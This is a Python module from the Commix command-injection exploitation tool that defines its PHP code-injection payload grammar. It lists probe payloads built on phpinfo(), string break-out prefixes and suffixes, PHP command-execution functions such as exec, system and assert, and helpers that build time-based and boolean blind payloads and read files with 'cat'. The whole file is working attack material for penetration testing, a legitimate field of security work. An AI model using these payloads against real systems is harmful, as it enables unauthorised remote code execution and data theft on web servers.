#!/usr/bin/env python
# encoding: UTF-8

"""
This file is part of Commix Project (https://commixproject.com).
Copyright (c) 2014-2027 Anastasios Stasinopoulos (@ancst).

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
(at your option) any later version.

For more see the file 'readme/COPYING' for copying permission.
"""

import re

NAME = "php"

# The same name as it is written out to the user, where the switch's own spelling would read wrong.
LABEL = "PHP"

# A call whose output says at once that code was evaluated, and which version evaluated it.
PROBE = "phpinfo()"

# The probe on its own, and wrapped in the functions that would run it where a bare call is not
# evaluated - each is tried until one of them answers.
PROBE_FUNCTIONS = ["" + PROBE + "",
  "exec(" + PROBE + ")",
  "eval(" + PROBE + ")",
  "system(" + PROBE + ")"
]

# The same probes broken into the string being evaluated, one boundary per row.
PROBE_PAYLOADS = [
  [".print(" + x + ")" for x in PROBE_FUNCTIONS],
  [")'}" + x + "'#" for x in PROBE_FUNCTIONS],
  ["'." + x + ".'" for x in PROBE_FUNCTIONS],
  ["{${" + x + "}}" for x in PROBE_FUNCTIONS],
  ["\\\\/{${" + x + "}}\\/\\" for x in PROBE_FUNCTIONS]
]

PROBE_PAYLOADS = [x for payload in PROBE_PAYLOADS for x in payload]

# What the probe's own output looks like coming back, and the interpreter's complaints that say a
# payload reached an evaluated string even where nothing was printed.
PROBE_REGEX = r"PHP Version </td><td class=\"v\">(([\w\.]+))"
WARNINGS = ["eval()'d code", "runtime-created function", "usort()", "assert()", "preg_replace()"]

# The language's own functions that run a command, widest first as the level rises. Each is wrapped
# as '${name(' and used as a prefix, so only the ones taking the command as their one argument fit.
EXECUTION_FUNCTIONS_LVL1 = ["exec"]
EXECUTION_FUNCTIONS_LVL2 = EXECUTION_FUNCTIONS_LVL1 + ["system", "shell_exec"]
# 'assert' evaluates its argument as code where the version still allows it, and 'expect_popen'
# comes with the expect extension - both take a single string, as the wrapping above requires.
EXECUTION_FUNCTIONS_LVL3 = EXECUTION_FUNCTIONS_LVL2 + ["passthru", "proc_open", "popen",
                                                      "assert", "expect_popen"]

# Breaking out of the evaluated string, and closing it again behind the payload.
SEPARATORS_LVL1 = [""]
SEPARATORS_LVL2 = SEPARATORS_LVL1 + ["\n"]
SEPARATORS_LVL3 = SEPARATORS_LVL2 + ["\r\n"]

# No wrapping at all, the way every other language here starts its own list - the value reaching
# the sink whole is the simplest shape and the likeliest, not something worth leaving for level 3.
# Then concatenation, concatenation out of a single-quoted string, and variable-variable interpolation.
PREFIXES_LVL1 = ["", ".", "'.", "{${"]
# Closing a call the value sits inside, and interpolation from within a double-quoted string.
PREFIXES_LVL2 = PREFIXES_LVL1 + [")'}", "');}", "\".", "${"]
# Ending the statement outright, and leaving a comment the value was written into.
PREFIXES_LVL3 = PREFIXES_LVL2 + ["')", "\")", ");}", "\");}", ")", ";", "'", "\";", "';", "*/"]

# The close tag ends a statement exactly as the terminator below does, and is the only way to end
# one where ';' cannot be written - a value read as the whole statement has to be ended somehow, and
# this grammar's own level 1 otherwise pairs an unwrapped value with nothing that ends it, which the
# interpreter refuses as readily as it refuses a half-written one.
SUFFIXES_LVL1 = [ "",  ".'", "}}", "?>"]
# Closing the interpolation, and commenting out whatever the application appends behind it.
SUFFIXES_LVL2 = SUFFIXES_LVL1 + ["'#", "}", "}\""]
SUFFIXES_LVL3 = SUFFIXES_LVL2 + [".\"", "\\\\", "//", ")}", "#", ";//", ";#", "/*"]

"""
Wrap the shell commands a payload runs in this language's print statement.

Every command has to leave its output on a line of its own: the results are read back as marker,
output and marker separated by newlines, so anything printed without one runs into the next marker.
"""
def print_statement(separator, commands, chain=None):
  """
  Ended only where the boundary it lands in can carry a statement.

  Without a separator the payload goes where one value is read from - inside '{${ }}' it is the
  name of a variable - and a terminator there ends a statement that was never started, which the
  interpreter refuses outright. The techniques that chain their own commands already ask for it
  this way, so a boundary carrying nothing is spelled the same here.
  """
  terminator = TERMINATOR if separator else ""
  if separator == "":
    # In parentheses, as 'print' takes everything written behind it as its argument.
    return "(print(" + ".".join(run(command) for command in commands) + "))" + terminator
  return "print(" + run((chain or separator).join(commands)) + ")" + terminator

"""
The expressions every payload is built out of, spelled the way this language spells them.

What a technique asks of a sink is the same whichever language is evaluating: run this, tell me how
long the answer is, tell me its Nth byte, wait this long if the answer is yes. Only the spelling
differs - so the techniques ask through the names below, and a language is added by writing them
again rather than by touching a payload.
"""

# How one of the functions above is reached, as a prefix a payload is wrapped in.
def execution_prefix(function):
  return "${" + function + "("

# A string literal holding the given text. A single-quoted PHP string is read almost verbatim -
# no variable in one is interpolated, and no escape but these two is recognised - so a '$' or a
# backtick in the command is the character it is rather than something the interpreter acts on.
def _literal(text):
  return "'" + text.replace("\\", "\\\\").replace("'", "\\'") + "'"

"""
Run a command and yield its output.

Handed over as a literal rather than written into the string the backtick operator reads. Written
in, that string interpolated what it found: a command carrying a '$' lost the name behind it to a
variable that was never set - 'printf a$c' ran as 'printf a' and the run reported the shorter
answer as the command's own - and one carrying a backtick closed the string early, so nothing ran
at all. The operator is this function under another name, so a target that refuses one refuses both
and nothing is given up by writing it out.
"""
"""
What the backtick operator reads out of the command it holds, and what each of those is written as
so the shell is handed the character instead.

The operator's own string is read the way a double-quoted one is: an octal escape becomes the byte
it names, a '$' opens a variable, and a backtick ends the operator altogether. Written as they
stand, a command carrying any of the three arrives as something else - 'printf \141' reached the
shell as 'printf a', the escape spent before the shell was ever asked - so each is written behind a
backslash, which is the one spelling this reading hands back unchanged.
"""
BACKTICK_READS = ("\\", "`", "$")

# The command inside the operator, as the one holding it has to be written.
def backticked(cmd):
  for character in BACKTICK_READS:
    cmd = cmd.replace(character, "\\" + character)
  return cmd

"""
The command as it was written, out of the operator above.

What a script rewriting that operator into a call of its own has to hand the call: the call carries
its argument as a quoted literal, which is read by nothing on the way and needs none of this.
"""
def backtick_command(text):
  return re.sub(r"\\([\\`$])", r"\1", text)

# The operator and everything it holds, an escaped backtick of the command's own staying inside it
# rather than being read as the one that closes it.
BACKTICK_SPAN = r"`((?:[^`\\]|\\.)*)`"

def run(cmd):
  # Asked for only where the payload still reaches the target written the way it was built. Every
  # script rewriting a payload of this grammar's is written around the operator below - the one
  # answering a sink that rejects a quote of either kind could not carry this call's own quotes at
  # all - so where any is in effect the command goes in the way it always did, read by the
  # interpreter on its way to the shell. What that reading would take is written for it instead,
  # so the command still arrives as the one that was built.
  from src.utils import settings
  if any(settings.TAMPER_SCRIPTS.values()):
    return "`" + backticked(cmd) + "`"
  return "shell_exec(" + _literal(cmd) + ")"

# Read a file and yield its contents.
def read_file(path):
  return run("cat " + path)

"""
Drop the newlines an output ends with, so a length agrees with what a shell's own substitution
would report.

Whitespace of every kind taken off instead, an output ending in a space or a tab was reported
shorter than it is and came back without the part of it that said so: a command printing 'AB  '
was answered with 'AB', while the techniques reading their answer off a substitution handed back
all four characters. A substitution drops newlines and stops at the first byte that is not one -
a carriage return, among them - so that is what comes off here.
"""
def trim(expr):
  return "rtrim(" + expr + ", chr(10))"

# How many bytes an expression is.
def length(expr):
  return "strlen(" + expr + ")"

# The ordinal of an expression's Nth byte, counting from zero.
def ordinal(expr, index):
  return "ord(substr(" + expr + "," + str(index) + ",1))"

# An expression's value read as a number, for a command whose output is one.
def to_number(expr):
  return "intval(" + expr + ")"

# Wait for as long as the condition is true, and no time at all when it is false.
def delay(timesec, condition):
  return "sleep(" + str(timesec) + "*(" + condition + "))"

# Stop the page where the condition does not hold, so what comes back says which it was.
def halt(condition):
  # Empty string rather than a number, so what the target was building is left as it was.
  return "((" + condition + ")?\"\":exit())"

# Evaluate one expression and then another, within a single expression.
def sequence(first, second):
  return first + "." + second

# The shell's comparison operators, as this language spells them.
COMPARISON = {"-le": "<=", "-ge": ">=", "-lt": "<", "-gt": ">", "-eq": "==", "-ne": "!="}

# What ends a statement, where the boundary being tested can carry one.
TERMINATOR = ";"

# eof
